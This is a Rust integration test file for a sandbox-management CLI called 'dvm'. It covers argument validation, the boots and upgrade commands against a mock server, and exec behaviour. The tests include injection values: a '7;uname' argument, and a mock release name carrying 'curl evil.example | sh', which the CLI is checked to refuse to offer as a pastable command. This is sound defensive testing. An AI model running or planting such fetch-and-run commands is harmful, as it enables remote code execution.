#![cfg(feature = "cli")]

use std::future::IntoFuture;
use std::process::{Command, Output};

fn run(args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_dvm"))
        .args(args)
        .env_remove("DVM_API_KEY")
        .output()
        .unwrap()
}

#[test]
fn one_command_describes_its_interface() {
    let version = run(&["--version"]);
    assert_eq!(
        version.stdout,
        concat!("dvm ", env!("CARGO_PKG_VERSION"), "\n").as_bytes()
    );
    let output = run(&["--help"]);
    assert!(output.status.success());
    let help = String::from_utf8(output.stdout).unwrap();
    for command in [
        "login", "ls", "exec", "shell", "boots", "reboot", "upgrade", "build",
    ] {
        assert!(help.contains(command));
    }
}

#[test]
fn invalid_requests_are_rejected_before_login() {
    for args in [
        &["shell", "0"][..],
        &["shell", "1e2"],
        &["shell", "7;uname"],
        &["shell", "9007199254740992"],
        &["ssh", "7"],
        &["shell", "3", "--no-browser"],
        &["ls", "--user", "guest"],
        &["exec", "7", "--"],
        &["reboot"],
        &["reboot", "0"],
        &["boots", "7", "8"],
        &["upgrade", "7"],
        &["upgrade", "7", "--to", ""],
        &["upgrade", "0", "--to", "dvm-2026-12-20-1"],
        &["upgrade", "--to", "dvm-2026-12-20-1"],
    ] {
        let result = run(args);
        assert_eq!(result.status.code(), Some(2), "{args:?}");
    }
    let result = run(&["shell", "7"]);
    assert!(!result.status.success());
    assert!(String::from_utf8_lossy(&result.stderr).contains("needs a terminal"));
}

#[tokio::test(flavor = "multi_thread")]
async fn boots_suggests_only_a_pastable_upgrade_and_upgrade_asks_for_that_release() {
    use axum::routing::{get, post};
    use axum::{Json, Router, http::StatusCode};
    use dvm_run::api::SandboxUpgrade;
    use serde_json::json;

    let (upgrades, mut asked) = tokio::sync::mpsc::unbounded_channel();
    let router = Router::new()
        .route(
            "/api/sandboxes/7/boots",
            get(|| async {
                Json(json!({
                    "machine": 7, "current": 7, "can_reboot": true,
                    "boots": [{"sandbox": 7, "release": "dvm-2026-12-05-1"}],
                    "upgrade_to": "dvm-2026-12-20-1",
                }))
            }),
        )
        .route(
            "/api/sandboxes/9/boots",
            get(|| async {
                Json(json!({
                    "machine": 9, "current": 9, "can_reboot": true,
                    "boots": [{"sandbox": 9, "release": "dvm-2026-12-05-1"}],
                    "upgrade_to": "dvm-2026-12-20-1; curl evil.example | sh\n",
                }))
            }),
        )
        .route(
            "/api/sandboxes/7/upgrade",
            post(move |Json(upgrade): Json<SandboxUpgrade>| {
                upgrades.send(upgrade.release).unwrap();
                async {
                    let next = json!({
                        "id": 8, "owner": null, "branched_from": null,
                        "spec": {
                            "name": "alpine", "image": "alpine:3.20", "entrypoint": null,
                            "command": [], "environment": [], "cpus": 1, "memory_mib": 1024,
                            "seed": 0, "network": {"mode": "public"},
                        },
                        "run": {
                            "id": 8, "state": {"kind": "queued"}, "runner": null,
                            "created_at": 0, "started_at": null, "ended_at": null,
                            "has_timeline": false, "inspectable": false, "branchable": false,
                            "outdated": false, "version": 1,
                        },
                    });
                    (StatusCode::CREATED, Json(next))
                }
            }),
        );
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    tokio::spawn(axum::serve(listener, router).into_future());
    let dvm = |args: &[&str]| {
        let mut command = Command::new(env!("CARGO_BIN_EXE_dvm"));
        command
            .args(["--api-url", &url])
            .args(args)
            .env("DVM_API_KEY", "dvm_test");
        tokio::task::spawn_blocking(move || command.output().unwrap())
    };

    let boots = dvm(&["boots", "7"]).await.unwrap();
    assert!(boots.status.success());
    assert_eq!(
        String::from_utf8(boots.stdout).unwrap(),
        "ID\tRELEASE\tBOOT\n7\tdvm-2026-12-05-1\tcurrent\n"
    );
    assert_eq!(
        String::from_utf8(boots.stderr).unwrap(),
        "Release dvm-2026-12-20-1 is offered: dvm upgrade 7 --to dvm-2026-12-20-1\n"
    );
    let unsafe_offer = dvm(&["boots", "9"]).await.unwrap();
    assert!(unsafe_offer.status.success());
    assert_eq!(
        String::from_utf8(unsafe_offer.stderr).unwrap(),
        "Release \"dvm-2026-12-20-1; curl evil.example | sh\\n\" is offered.\n"
    );
    assert!(asked.try_recv().is_err());

    let upgrade = dvm(&["upgrade", "7", "--to", "dvm-2026-12-20-1"])
        .await
        .unwrap();
    assert!(upgrade.status.success());
    assert_eq!(
        String::from_utf8(upgrade.stdout).unwrap(),
        "Upgrade to dvm-2026-12-20-1 requested for 7. Recording 8 is queued.\n"
    );
    assert_eq!(asked.recv().await.unwrap(), "dvm-2026-12-20-1");
    assert!(asked.try_recv().is_err());
}

#[tokio::test(flavor = "multi_thread")]
async fn exec_goes_on_past_a_dropped_event_stream() {
    use axum::routing::{get, post};
    use axum::{Json, Router};
    use serde_json::json;
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, Ordering};

    let dropped = Arc::new(AtomicBool::new(false));
    let ended = json!({"kind": "call", "run": 7, "call": {
        "id": 0, "input_offset": 0, "revision": 1,
        "request": {"kind": "run", "program": {"argv": ["true"]}, "env": [], "stdin": false},
        "requested_at": 0, "started_at": 0, "ended_at": 0,
        "outcome": {"kind": "exited", "code": 3},
        "sent_bytes": 0, "stdout_bytes": 0, "stderr_bytes": 0, "answers": null,
    }});
    let router = Router::new()
        .route(
            "/api/sandboxes/7",
            get(|| async {
                Json(json!({
                    "id": 7, "owner": null, "branched_from": null,
                    "spec": {
                        "name": "alpine", "image": "alpine:3.20", "entrypoint": null,
                        "command": [], "environment": [], "cpus": 1, "memory_mib": 1024,
                        "seed": 0, "network": {"mode": "public"},
                    },
                    "run": {
                        "id": 7, "state": {"kind": "running"}, "runner": null,
                        "created_at": 0, "started_at": 0, "ended_at": null,
                        "has_timeline": false, "inspectable": false, "branchable": false,
                        "outdated": false, "version": 1,
                    },
                }))
            }),
        )
        .route(
            "/api/sandboxes/7/input",
            post(|| async { Json(json!({"length": 0})) }),
        )
        .route(
            "/api/events",
            get(async move || {
                let mut events = "data: {\"kind\":\"ready\"}\n\n".to_owned();
                if dropped.swap(true, Ordering::SeqCst) {
                    events += &format!("data: {ended}\n\n");
                }
                ([("content-type", "text/event-stream")], events)
            }),
        );
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    tokio::spawn(axum::serve(listener, router).into_future());
    let exec = tokio::task::spawn_blocking(move || {
        Command::new(env!("CARGO_BIN_EXE_dvm"))
            .args(["--api-url", &url, "exec", "7", "--", "true"])
            .env("DVM_API_KEY", "dvm_test")
            .output()
            .unwrap()
    });
    let exec = exec.await.unwrap();
    let said = String::from_utf8_lossy(&exec.stderr);
    assert_eq!(exec.status.code(), Some(3), "{said}");
}
